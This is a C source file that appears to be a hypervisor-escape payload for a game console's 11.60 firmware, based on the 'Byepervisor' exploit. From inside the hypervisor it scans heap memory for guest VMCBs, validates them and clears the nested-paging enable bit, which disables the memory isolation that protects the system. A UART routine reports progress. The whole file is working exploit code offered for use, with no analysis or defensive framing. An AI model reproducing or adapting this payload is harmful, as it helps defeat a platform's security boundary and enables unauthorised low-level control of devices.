/*
 * Startup-AP payload for 11.60, based on the Byepervisor AP payload. The
 * hooked startup_mp call runs it inside the HV, where it turns off nested
 * paging for the GameOS VMCBs and then jumps on to the real init callback.
 */
#include "break_hv_params.h"
#include <stdint.h>

#define VMCB_IOPM_BASE_PA 0x40
#define VMCB_MSRPM_BASE_PA 0x48
#define VMCB_ASID 0x58
#define VMCB_NESTED_CTRL 0x90
#define VMCB_NESTED_CR3 0xB0
#define VMCB_CLEAN 0xC0
#define VMCB_GUEST_CR3 0x550
#define VMCB_GUEST_RIP 0x578

#define MARK_ENTERED 0x454E544552454431ULL /* "ENTERED1" */
#define MARK_DONE 0x444F4E452D415031ULL    /* "DONE-AP1" */
#define MODE_STRIKE 0x31454B4952545356ULL  /* "VSTRIKE1" */

#define read64(p) (*(volatile uint64_t *)(uintptr_t)(p))
#define read32(p) (*(volatile uint32_t *)(uintptr_t)(p))
#define write64(p, v) (*(volatile uint64_t *)(uintptr_t)(p) = (uint64_t)(v))
#define write32(p, v) (*(volatile uint32_t *)(uintptr_t)(p) = (uint32_t)(v))

#define UART_TX_PA  0xC1010104ULL
#define UART_BSY_PA 0xC101010CULL

/* Wake-side Titania UART bring-up: the pinmux/clock/gate state set in gameOS
 * does not necessarily survive S3. Init before the first 'A' marker. Idempotent
 * (same values the gameOS loader writes); guarded so only the first AP runs
 * the full sequence - the others just wait for the flag. */
/* .bss is discarded by link.ld, so the flag lives in .data with a nonzero
 * "armed" magic. First AP to xchg it to 0 runs the init; the rest skip. */
static volatile int bhv_uart_inited = 0x12345678;

static void bhv_uart_init(uint64_t dmap) {
  if (!__sync_lock_test_and_set(&bhv_uart_inited, 0))
    return;

#define BREG(off) (*(volatile uint32_t *)(uintptr_t)(dmap + (off)))
  BREG(0xC0115110) = 0x200;         /* write-only: SET, no read-modify-write */
#undef BREG
}

static void bhv_uart_putc(uint64_t dmap, uint8_t c) {
  volatile uint32_t *busy = (volatile uint32_t *)(uintptr_t)(dmap + UART_BSY_PA);
  uint32_t timeout = 0x100000;
  while (((*busy) & 0x20) == 0) {
    if (--timeout == 0)
      return;
  }
  *(volatile uint32_t *)(uintptr_t)(dmap + UART_TX_PA) = (uint32_t)c & 0xFF;
}

static __attribute__((noinline)) void vmcb_write64(uint64_t p, uint64_t v) {
  write64(p, v);
}

static __attribute__((noinline)) void vmcb_write32(uint64_t p, uint32_t v) {
  write32(p, v);
}

/* On 11.60 the HV heap and pcpus globals the legacy path reads are still zero
 * while the startup AP runs. Find this AP's VMCB by its guest CR3 and RIP, use
 * its ASID as the GameOS ASID, and write nothing unless the scan finds exactly
 * one such VMCB and sixteen valid GameOS VMCBs. */
static void vmcb_disable_np_1160(uint64_t *param) {
  /* param[3] carries the HV region base: 0x62800000 on retail/devkit,
   * the EFI-derived base on Pro (0x8E0000000). The regular bounds are
   * exactly region+0x200000 .. region+0x1000000. */
  const uint64_t hv_region = param[3] ? param[3] : 0x62800000ULL;
  /* Loader passes the contiguous mapped run (Viola unpublishes part of the
   * carveout). Older loaders leave these zero, so the defaults stay. */
  uint64_t heap_lo = hv_region + 0x200000ULL;
  uint64_t heap_hi = hv_region + 0x1000000ULL;
  if (param[8] && param[9] > param[8]) {
    heap_lo = param[8];
    heap_hi = param[9];
  }  const uint64_t skip_lo = param[10];
  const uint64_t skip_hi = param[11];
  const uint64_t dmap = param[1];
  const uint64_t needle_rip = param[5];
  const uint64_t needle_cr3 = param[6];
  volatile uint64_t *result = (volatile uint64_t *)(uintptr_t)param[2];
  volatile uint64_t *ext = (volatile uint64_t *)(uintptr_t)param[4];
  uint64_t self_pa = 0, self_count = 0;
  uint64_t self_nctl = 0, self_ncr3 = 0, self_iopm = 0, self_msrpm = 0;
  uint64_t self_asid = 0;
  uint64_t targets = 0, self_selected = 0, written = 0, verified = 0;
  uint64_t error = 0;

  result[0] = MARK_ENTERED;
  result[1] = MODE_STRIKE;
  bhv_uart_init(dmap);
  bhv_uart_putc(dmap, 'A');

  for (uint64_t pa = heap_lo; pa < heap_hi; pa += 0x1000) {
    uint64_t p = dmap + pa;
    if (pa >= skip_lo && pa < skip_hi) {
      pa = skip_hi - 0x1000;
      continue;
    }
    if (read64(p + VMCB_GUEST_CR3) == needle_cr3 &&
        read64(p + VMCB_GUEST_RIP) == needle_rip) {
      if (self_count++ == 0) {
        self_pa = pa;
        self_nctl = read64(p + VMCB_NESTED_CTRL);
        self_ncr3 = read64(p + VMCB_NESTED_CR3);
        self_asid = read32(p + VMCB_ASID);
        self_iopm = read64(p + VMCB_IOPM_BASE_PA);
        self_msrpm = read64(p + VMCB_MSRPM_BASE_PA);
      }
    }
  }

  if (self_count != 1) {
    error = 1;
  } else if (self_nctl != 9 || self_asid == 0 || self_asid >= 16 ||
             (self_ncr3 & 0xfff) != 0 || self_ncr3 < heap_lo ||
             self_ncr3 >= heap_hi || (self_iopm & 0xfff) != 0 ||
             self_iopm < heap_lo || self_iopm >= heap_hi) {
    error = 2;
  }

  if (error == 0) {
    for (uint64_t pa = heap_lo; pa < heap_hi; pa += 0x1000) {
      uint64_t p = dmap + pa;
      if (pa >= skip_lo && pa < skip_hi) {
        pa = skip_hi - 0x1000;
        continue;
      }
      uint64_t ncr3 = read64(p + VMCB_NESTED_CR3);
      uint64_t iopm = read64(p + VMCB_IOPM_BASE_PA);
      if (read64(p + VMCB_NESTED_CTRL) == 9 &&
          read32(p + VMCB_ASID) == self_asid && (ncr3 & 0xfff) == 0 &&
          ncr3 >= heap_lo && ncr3 < heap_hi && (iopm & 0xfff) == 0 &&
          iopm >= heap_lo && iopm < heap_hi) {
        targets++;
        if (pa == self_pa)
          self_selected = 1;
      }
    }
    if (targets != 16)
      error = 3;
    else if (!self_selected)
      error = 4;
  }

  /* No hypervisor write is reachable until all cardinality and identity
   * checks above pass. */
  if (error == 0) {
    for (uint64_t pa = heap_lo; pa < heap_hi; pa += 0x1000) {
      uint64_t p = dmap + pa;
      if (pa >= skip_lo && pa < skip_hi) {
        pa = skip_hi - 0x1000;
        continue;
      }
      uint64_t nctl = read64(p + VMCB_NESTED_CTRL);
      uint64_t ncr3 = read64(p + VMCB_NESTED_CR3);
      uint64_t iopm = read64(p + VMCB_IOPM_BASE_PA);
      if (nctl == 9 && read32(p + VMCB_ASID) == self_asid &&
          (ncr3 & 0xfff) == 0 && ncr3 >= heap_lo && ncr3 < heap_hi &&
          (iopm & 0xfff) == 0 && iopm >= heap_lo && iopm < heap_hi) {
        vmcb_write64(p + VMCB_NESTED_CTRL, nctl & ~1ULL);
        vmcb_write32(p + VMCB_CLEAN, 0);
        written++;
      }
    }
    for (uint64_t pa = heap_lo; pa < heap_hi; pa += 0x1000) {
      uint64_t p = dmap + pa;
      if (pa >= skip_lo && pa < skip_hi) {
        pa = skip_hi - 0x1000;
        continue;
      }
      uint64_t ncr3 = read64(p + VMCB_NESTED_CR3);
      uint64_t iopm = read64(p + VMCB_IOPM_BASE_PA);
      if (read64(p + VMCB_NESTED_CTRL) == 8 &&
          read32(p + VMCB_ASID) == self_asid && (ncr3 & 0xfff) == 0 &&
          ncr3 >= heap_lo && ncr3 < heap_hi && (iopm & 0xfff) == 0 &&
          iopm >= heap_lo && iopm < heap_hi && read32(p + VMCB_CLEAN) == 0)
        verified++;
    }
    if (written != 16 || verified != 16)
      error = 5;
  }

  ext[0] = error;
  ext[1] = self_pa;
  ext[2] = self_count;
  ext[3] = targets;
  ext[4] = self_ncr3;
  ext[5] = self_asid;
  ext[6] = self_iopm;
  ext[7] = self_msrpm;
  ext[8] = written;
  ext[9] = verified;
  result[2] = self_pa;
  result[5] = error;
  result[6] = written;
  result[7] = verified;
  bhv_uart_putc(dmap, 'V');
  bhv_uart_putc(dmap, error ? ('0' + (uint8_t)(error & 0xF)) : '0');
  bhv_uart_putc(dmap, (uint8_t)('0' + (written & 0xF)));
  result[3] = MARK_DONE;
}

static void vmcb_disable_np_legacy(uint64_t *param) {
  uint64_t dmap = param[1];
  uint64_t hv_heap_off = param[4];
  uint64_t pcpus = param[5];
  uint64_t heap;

  write64(param[2], 0xcafedead00001337ULL);
  heap = read64(dmap + hv_heap_off);

  for (int core = 0; core < 16; core++) {
    uint64_t pcpu = read64(dmap + pcpus + (uint64_t)core * sizeof(uint64_t));
    uint64_t vmcb, vpa, old;
    if (!pcpu)
      continue;
    vmcb = read64(dmap + (pcpu - heap) + 0xa8);
    if (!vmcb)
      continue;
    vpa = vmcb - heap;
    old = read64(dmap + vpa + VMCB_NESTED_CTRL);
    write64(dmap + vpa + VMCB_NESTED_CTRL, old & ~1ULL);
    write32(dmap + vpa + VMCB_CLEAN, 0);
  }
}

void vmcb_disable_np(uint64_t *param) {
  if (param[7] == AP_MODE_1160)
    vmcb_disable_np_1160(param);
  else
    vmcb_disable_np_legacy(param);
}
